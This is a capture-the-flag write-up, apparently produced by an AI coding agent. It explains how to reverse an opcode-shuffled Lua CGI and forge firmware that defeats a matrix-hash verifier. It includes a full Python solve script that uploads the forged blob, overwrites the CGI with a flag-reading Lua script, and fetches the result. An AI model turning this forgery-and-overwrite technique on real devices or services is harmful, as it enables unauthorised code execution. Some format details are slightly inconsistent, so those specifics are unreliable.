# Greyhats Link — Rev (996 pts)

**Flag:** `grey{i_love_luanear_algebra_8b027014-aaed-4946-b50a-31adae63964d}`

## Challenge

> My Greyhats Link router is bricked and stuck on the firmware recovery page. The upload seems to reject everything I throw at it. Can you figure out what it wants?

Connection: `http://<instance>.challs.nusgreyhats.org/` — the live instance serves a fake router "Firmware Recovery" page via CGI. The handout ships a local version of the same service to reverse.

Handout: `dist-greyhats-link.zip` (a containerised web service including `index.cgi`).

## Recon

Extracting the ZIP reveals an OpenWrt-style CGI setup. The entry point `/cgi-bin/index.cgi` is **not** a compiled ELF — running `file` on it identifies it as **Lua 5.4 bytecode** (magic `\x1bLua`).

### Patched Lua VM — opcode remapping

The service ships its own Lua interpreter rather than the stock one. Disassembling with the system `luac -l` produces misleading output because the bundled compiler has its **arithmetic opcode table shuffled**:

| Stock `luac` label | Actual semantics in this VM |
|---|---|
| `MUL` / `MULK` | **addition** |
| `BXOR` / `BXORK` | **multiplication** |
| `ADD` / `ADDK` | **xor** |

This is the first barrier: reading the bytecode listing naively gives wrong arithmetic. The correct map was recovered by cross-referencing the constant pool (known string values) against the instruction stream and the bundled binary's opcode dispatch table.

### Firmware format

After applying the opcode map, the bytecode parses a binary blob using these header fields (all little-endian 32-bit):

| Offset | Field | Meaning |
|---|---|---|
| 0–3 | magic | must equal `GREY` |
| 8–11 | `h` | start of payload region |
| 12–15 | `n` | number of section entries |
| 52–55 | `z` | total payload size |

Section entries are 12 bytes each, packed at offset `56 + 16*(i-1)`:

| Field | Size | Meaning |
|---|---|---|
| `t` | 4 B | section type (1 = CGI body, 6 = key material) |
| `o` | 4 B | offset into payload |
| `k` | 4 B | length of section data |

The "payload" is the raw bytes at `fw[h : h+z]`.

### Verifier logic

The CGI implements a **matrix-digest verifier** over $\mathbb{F}_{251}$ (i.e. integers mod 251, which is prime):

1. Every 16 bytes of every **type-1** section is XOR-masked with a seed-dependent LCG keystream and then treated as a row-major $4 \times 4$ matrix over $\mathbb{F}_{251}$.
2. These block-matrices are **right-multiplied in order** into an accumulator initialised to $I_4$.
3. The resulting $4 \times 4$ digest matrix must equal the matrix encoded in the first **type-6** section (also 16 bytes, same LCG-XOR interpretation, seed 0).
4. On success the first type-1 section's raw bytes are written over the CGI file at `arg[0]`, replacing the verifier with whatever was in that section, and the server prints "Success!".

So the check is: $D \cdot K = I_4 \pmod{251}$, where $D$ is the digest of all type-1 sections and $K$ is the type-6 key matrix — meaning $K$ must be the **matrix inverse of the digest**.

## Vulnerability / key insight

### Freely-chosen key + adjustable digest block

The type-6 key $K$ is **our choice** — we write it into the firmware. If we can freely set $K$ and also freely set the digest $D$, we need:

$$D = K^{-1} \pmod{251}$$

But we cannot choose $D$ directly; it is derived from the type-1 sections. The trick is to split the type-1 content into two parts:

1. **Fixed functional block** — the replacement CGI script we want to inject (e.g. a Lua one-liner that reads `/flag.txt`). Its contribution to the digest is some fixed matrix $S$.
2. **Adjustment block** — exactly 16 bytes we choose freely. Their contribution is a single block-matrix $A$.

The digest satisfies $D = S \cdot A$. We need $S \cdot A \cdot K = I$, so:

$$A = S^{-1} \cdot K^{-1} \pmod{251}$$

Both inverses exist with high probability over $\mathbb{F}_{251}$ (a random $4 \times 4$ matrix over a prime field is invertible with probability $\approx 0.997 \times 0.969 \times \ldots$). If either is singular, we resample $K$ and retry. Finding a valid $(K, A)$ pair typically takes 1–2 iterations.

The only subtlety is the LCG-XOR encoding: each byte of $A$ must satisfy $(b \oplus \text{lcg}[i]) \bmod 251 = A_{i}$. Since xor is a bijection on bytes but XOR then mod 251 may collide for two distinct bytes with value ≥ 251, we pick the smallest valid byte for each position — a solution always exists because the LCG output is in $[0, 250]$ (reducing by P) and each target value 0–250 has exactly one preimage in $[0, 255]$ after XOR.

### Why this is a general technique

This is a **chosen-block attack on a linear hash**. Whenever a digest is computed as a product (or sum) of block-dependent terms over a group/ring, and the attacker can append or insert an arbitrary block, the attacker can solve for a block that steers the digest to any target — as long as the algebraic inverse is efficient. Matrix rings over $\mathbb{F}_p$ are a common CTF instance of this pattern (also seen in block-cipher key-schedule attacks and linear-feedback hash designs).

## Exploitation

### Step 1 — reverse the opcode map

Run the bundled `luac -l index.cgi` against the patched interpreter to get the bytecode listing, then map arithmetic opcodes to their true semantics. This recovers the firmware-parsing logic and the verifier.

### Step 2 — implement the LCG and matrix primitives

`construct_key.py` contains:
- `lcg_bytes(seed)` — 16-byte LCG stream (64-bit LCG, output bits 16–23, reduced mod 251)
- `block_matrix(block, seed)` — decode 16 raw bytes at a given seed position to a $4 \times 4$ matrix
- `matmul(a, b)` — $4 \times 4$ product mod 251
- `mat_inv(m)` — Gauss-Jordan inverse mod 251 (returns `None` if singular)
- `encode_matrix(m, seed)` — invert the LCG-XOR encoding to get the raw bytes for a target matrix

### Step 3 — find a valid (key, adjustment) pair

`construct_payload.py`:

1. Compute $S = \text{digest}(\text{CGI script bytes padded to multiple of 16})$.
2. Draw random 16-byte $K$.
3. Check $K^{-1}$ and $S^{-1}$ exist; if not, retry.
4. Compute $A = S^{-1} \cdot K^{-1}$.
5. Encode $A$ back to raw bytes via `encode_matrix`. If any byte has no valid preimage (impossible in practice given the LCG range), retry.
6. Write `constructed_key.txt` (hex of $K$) and `adjust.bin` (filler + 16-byte $A$ blob).

### Step 4 — assemble the firmware blob

`make_fw.py` builds `firmware.bin`:

```
Offset 0–3   : "GREY"
Offset 8–11  : h = 127
Offset 12–15 : n = 3
Offset 52–55 : z = 16 + len(cgi_script) + len(adjust)
Offset 56    : section 1 — t=6, o=0, k=16          (key)
Offset 72    : section 2 — t=1, o=16, k=len(script) (replacement CGI)
Offset 88    : section 3 — t=1, o=16+len(script), k=len(adjust) (adjustment)
Offset 127   : payload = key_bytes + cgi_script + filler + adjust_block
```

The replacement CGI is a Lua one-liner:

```lua
#!/usr/local/bin/lua
io.write('Content-Type: text/plain\r\n\r\n')
local f = io.open('/flag.txt', 'rb')
io.write(f:read('*a'))
```

### Step 5 — upload and read the flag

`solve.py`:
1. Calls `construct_payload.main()` and `make_fw.main_out()` to build the firmware.
2. POSTs it to `<base>/cgi-bin/index.cgi` as a multipart/form-data upload (`firmware` field).
3. Verifies "Success!" appears in the response.
4. GETs `<base>/cgi-bin/index.cgi` — the verifier has now been replaced by the injected script, which reads and prints `/flag.txt`.

### Full solve script

```python
# solve/attempt-codex-01/solve.py
#!/usr/bin/env python3
import sys
import urllib.request
import urllib.parse

import construct_payload
import make_fw


def build_firmware(path):
    construct_payload.main()
    make_fw.main_out(path)


def post_firmware(base, fw):
    boundary = "----greyhatslinkcodex"
    body = (
        f"--{boundary}\r\n"
        'Content-Disposition: form-data; name="firmware"; filename="fw.bin"\r\n'
        "Content-Type: application/octet-stream\r\n\r\n"
    ).encode() + fw + f"\r\n--{boundary}--\r\n".encode()
    req = urllib.request.Request(
        urllib.parse.urljoin(base, "/cgi-bin/index.cgi"),
        data=body,
        headers={"Content-Type": f"multipart/form-data; boundary={boundary}"},
        method="POST",
    )
    with urllib.request.urlopen(req, timeout=10) as resp:
        text = resp.read().decode("utf-8", "replace")
    if "Success!" not in text:
        raise RuntimeError("firmware was not accepted")


def fetch_flag(base):
    with urllib.request.urlopen(urllib.parse.urljoin(base, "/cgi-bin/index.cgi"), timeout=10) as resp:
        return resp.read().decode("utf-8", "replace")


def main():
    if len(sys.argv) != 2:
        raise SystemExit(f"usage: {sys.argv[0]} <base-url>")
    base = sys.argv[1].rstrip("/") + "/"
    fw_path = "solve/attempt-codex-01/firmware.bin"
    build_firmware(fw_path)
    fw = open(fw_path, "rb").read()
    post_firmware(base, fw)
    print(fetch_flag(base))


if __name__ == "__main__":
    main()
```

Run as:

```
python3 solve/attempt-codex-01/solve.py http://<instance>.challs.nusgreyhats.org/
```

## Flag + lesson

`grey{i_love_luanear_algebra_8b027014-aaed-4946-b50a-31adae63964d}`

The flag itself is a pun: "lua**near** algebra" = Lua + linear algebra.

**Why it worked:** the firmware verifier is a linear hash — a running product of block-matrices over $\mathbb{F}_{251}$. Because the attacker controls both the key material (type-6) and can append an arbitrary 16-byte block (type-1), they can solve $D \cdot K = I$ exactly using matrix inversion, with no brute force. The barrier was entirely in reversing the patched Lua VM's opcode table: once the true arithmetic semantics were recovered, the math fell out cleanly.

**Reusable lesson:** when a "cryptographic" check is a product of attacker-supplied terms over any group where inverses are cheap (matrix rings mod prime, polynomial rings, XOR chains, etc.), the attacker can always forge a valid input by solving for a single adjustment term. The security of such schemes depends entirely on the attacker *not* controlling any of the factors — a design assumption that collapses here because the upload accepts arbitrary sections.
